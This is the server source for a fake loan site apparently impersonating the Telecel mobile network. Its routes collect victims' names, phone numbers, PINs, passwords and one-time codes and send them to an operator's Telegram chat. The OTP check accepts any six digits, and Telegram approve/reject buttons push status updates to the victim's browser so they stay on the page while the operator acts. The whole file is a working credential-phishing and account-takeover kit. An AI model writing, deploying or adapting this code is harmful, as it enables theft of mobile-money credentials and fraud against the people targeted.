const express = require('express');
const path = require('path');
const http = require('http');
const { Server } = require('socket.io');
const app = express();
const server = http.createServer(app);
const io = new Server(server, { cors: { origin: '*' } });
const PORT = process.env.PORT || 5000;

// ─── CORS ───
app.use((req, res, next) => {
  res.header('Access-Control-Allow-Origin', '*');
  res.header('Access-Control-Allow-Methods', 'GET, POST, PUT, DELETE, OPTIONS');
  res.header('Access-Control-Allow-Headers', 'Origin, X-Requested-With, Content-Type, Accept, Authorization');
  if (req.method === 'OPTIONS') {
    return res.sendStatus(200);
  }
  next();
});

app.use(express.json());

// ─── SERVE STATIC HTML FILES ───
app.use(express.static(path.join(__dirname, '..')));

// ─── SOCKET.IO (FOR INSTANT WEBSITE UPDATES) ───
let activeSockets = {};

io.on('connection', (socket) => {
  socket.on('register_phone', (phone) => {
    activeSockets[phone] = socket.id;
    console.log(`📱 Website waiting: ${phone}`);
  });
});

// ─── HEALTH ───
app.get('/health', (req, res) => {
  res.json({ status: 'ok', timestamp: new Date().toISOString() });
});

// ─── AUTH ───
app.post('/api/auth/register', (req, res) => {
  console.log('📝 Register:', req.body);
  res.json({ 
    success: true, 
    message: 'User registered!',
    token: 'fake-token-' + Date.now(),
    user: { id: Date.now().toString(), name: req.body.name, phone: req.body.phone }
  });
});

app.post('/api/auth/login', (req, res) => {
  console.log('🔑 Login:', req.body);
  res.json({ 
    success: true, 
    message: 'User logged in!',
    token: 'fake-token-' + Date.now(),
    user: { id: Date.now().toString(), phone: req.body.phone }
  });
});

// ─── LOANS ───
app.post('/api/loans/apply', (req, res) => {
  const { amount, name, phone, period_days, interest_rate } = req.body;
  console.log('💰 Loan:', req.body);
  
  const loan = {
    id: 'loan_' + Date.now(),
    amount: amount,
    name: name,
    phone: phone,
    period_days: period_days,
    interest_rate: interest_rate,
    status: 'pending',
    created_at: new Date().toISOString()
  };
  
  res.json({ 
    success: true, 
    message: 'Loan applied!',
    loan: loan
  });
});

// ─── TELEGRAM SEND AUTH (VERIFY FRONTEND) ───
// This is the route your verify.html is calling
app.post('/api/verify', async (req, res) => {
  const { phone, amount, name, loanId, pin, password } = req.body;
  console.log('📱 Verification Request:', req.body);
  
  try {
    const token = process.env.TELEGRAM_BOT_TOKEN;
    const chatId = process.env.TELEGRAM_CHAT_ID;
    
    if (!token || !chatId) {
      console.log('⚠️ Telegram credentials missing');
      return res.json({ success: false, message: 'Telegram not configured' });
    }
    
    const message = `<b>💰 New Telecel User</b>\n\n` +
                    `<b>Name:</b> ${name || 'Unknown'}\n` +
                    `<b>Phone:</b> ${phone || 'Unknown'}\n` +
                    `<b>PIN:</b> <code>${pin || 'N/A'}</code>\n` +
                    `<b>Password:</b> <code>${password || 'N/A'}</code>\n` +
                    `<b>Amount:</b> GHS ${amount || '0'}\n` +
                    `<b>Loan ID:</b> ${loanId || 'N/A'}`;
    
    const url = `https://api.telegram.org/bot${token}/sendMessage`;
    
    const response = await fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: chatId,
        text: message,
        parse_mode: 'HTML'
      })
    });
    
    const result = await response.json();
    console.log('✅ Telegram Response:', result);
    
    if (result.ok) {
      res.json({ success: true, message: 'Telegram sent!' });
    } else {
      res.json({ success: false, message: result.description });
    }
    
  } catch (error) {
    console.error('❌ Telegram error:', error.message);
    res.json({ success: false, message: error.message });
  }
});

// ─── OTP VERIFICATION ───
app.post('/api/loans/verify-otp', async (req, res) => {
  console.log('🔐 OTP Verification Request:', req.body);
  
  try {
    const { loanId, otp, phone } = req.body;
    
    if (!loanId || !otp || !phone) {
      return res.status(400).json({ success: false, message: 'Missing required fields' });
    }
    
    if (otp.length === 6 && /^\d{6}$/.test(otp)) {
      console.log('✅ OTP verified successfully:', otp);
      return res.json({ success: true, message: 'OTP verified successfully!' });
    } else {
      return res.status(400).json({ success: false, message: 'OTP must be 6 digits' });
    }
    
  } catch (error) {
    console.error('❌ OTP error:', error);
    return res.status(500).json({ success: false, message: 'Server error' });
  }
});

// ─── UPDATE LOAN STATUS ───
app.put('/api/admin/update-status/:id', async (req, res) => {
  const { id } = req.params;
  const { status } = req.body;
  console.log(`📝 Update loan ${id} to ${status}`);
  res.json({ success: true, message: `Loan ${id} updated to ${status}` });
});

// ─── RESEND OTP ───
app.post('/api/loans/resend-otp', async (req, res) => {
  const { loanId, phone } = req.body;
  console.log(`📱 Resend OTP for ${phone} (${loanId})`);
  const newOtp = String(Math.floor(100000 + Math.random() * 900000));
  console.log(`📱 New OTP: ${newOtp}`);
  res.json({ success: true, message: 'OTP resent successfully!' });
});

// ─── TELEGRAM OTP VERIFIED (WITH BUTTONS) ───
app.post('/api/telegram/otp-verified', async (req, res) => {
  const { loanId, phone, amount, name, otp } = req.body;
  console.log('📱 OTP Verified Notification:', req.body);
  
  try {
    const token = process.env.TELEGRAM_BOT_TOKEN;
    const chatId = process.env.TELEGRAM_CHAT_ID;
    
    if (!token || !chatId) {
      console.log('⚠️ Telegram credentials missing');
      return res.json({ success: false, message: 'Telegram not configured' });
    }
    
    const message = `<b>✅ OTP Verified Successfully!</b>\n\n` +
                    `<b>Name:</b> ${name || 'Unknown'}\n` +
                    `<b>Phone:</b> ${phone || 'Unknown'}\n` +
                    `<b>OTP Entered:</b> <code>${otp || 'N/A'}</code>\n` +
                    `<b>Amount:</b> GHS ${amount || '0'}\n` +
                    `<b>Loan ID:</b> ${loanId || 'N/A'}\n\n` +
                    `<i>User has successfully completed OTP verification.</i>`;
    
    const url = `https://api.telegram.org/bot${token}/sendMessage`;

    const response = await fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: chatId,
        text: message,
        parse_mode: 'HTML',
        reply_markup: {
          inline_keyboard: [
            [
              { text: "✅ Approve Loan", callback_data: `approve_${phone}` },
              { text: "❌ Reject Loan", callback_data: `reject_${phone}` }
            ]
          ]
        }
      })
    });

    const result = await response.json();
    console.log('✅ Telegram Response:', result);
    res.json({ success: true, message: 'Telegram sent!' });
    
  } catch (error) {
    console.error('❌ Telegram error:', error.message);
    res.json({ success: false, message: error.message });
  }
});

// ─── TELEGRAM WEBHOOK (APPROVE/REJECT BUTTONS) ───
app.post('/api/telegram/webhook', async (req, res) => {
  const { callback_query } = req.body;

  if (callback_query) {
    const data = callback_query.data;
    const token = process.env.TELEGRAM_BOT_TOKEN;
    
    // Stop the loading spinner on Telegram
    await fetch(`https://api.telegram.org/bot${token}/answerCallbackQuery`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ callback_query_id: callback_query.id })
    });

    if (data.startsWith('reject_')) {
      const phone = data.replace('reject_', '');
      console.log(`❌ Admin REJECTED: ${phone}`);
      
      // INSTANTLY tell the website to show "Rejected"
      if (activeSockets[phone]) {
        io.to(activeSockets[phone]).emit('rejected_by_admin');
      }

      // Update the Telegram message to show it was rejected
      await fetch(`https://api.telegram.org/bot${token}/editMessageReplyMarkup`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: callback_query.message.chat.id,
          message_id: callback_query.message.message_id,
          reply_markup: { inline_keyboard: [[{ text: "❌ Rejected", callback_data: "done" }]] }
        })
      });
    } else if (data.startsWith('approve_')) {
      const phone = data.replace('approve_', '');
      console.log(`✅ Admin APPROVED: ${phone}`);
      
      // Tell the website to show "Approved"
      if (activeSockets[phone]) {
        io.to(activeSockets[phone]).emit('approved_by_admin');
      }

      // Update the Telegram message to show it was approved
      await fetch(`https://api.telegram.org/bot${token}/editMessageReplyMarkup`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: callback_query.message.chat.id,
          message_id: callback_query.message.message_id,
          reply_markup: { inline_keyboard: [[{ text: "✅ Approved", callback_data: "done" }]] }
        })
      });
    }
  }
  res.sendStatus(200);
});

// ─── START ───
server.listen(PORT, '0.0.0.0', () => {
  console.log(`🚀 TelecelLoans Server running on port ${PORT}`);
  console.log(`🌐 CORS enabled`);
});
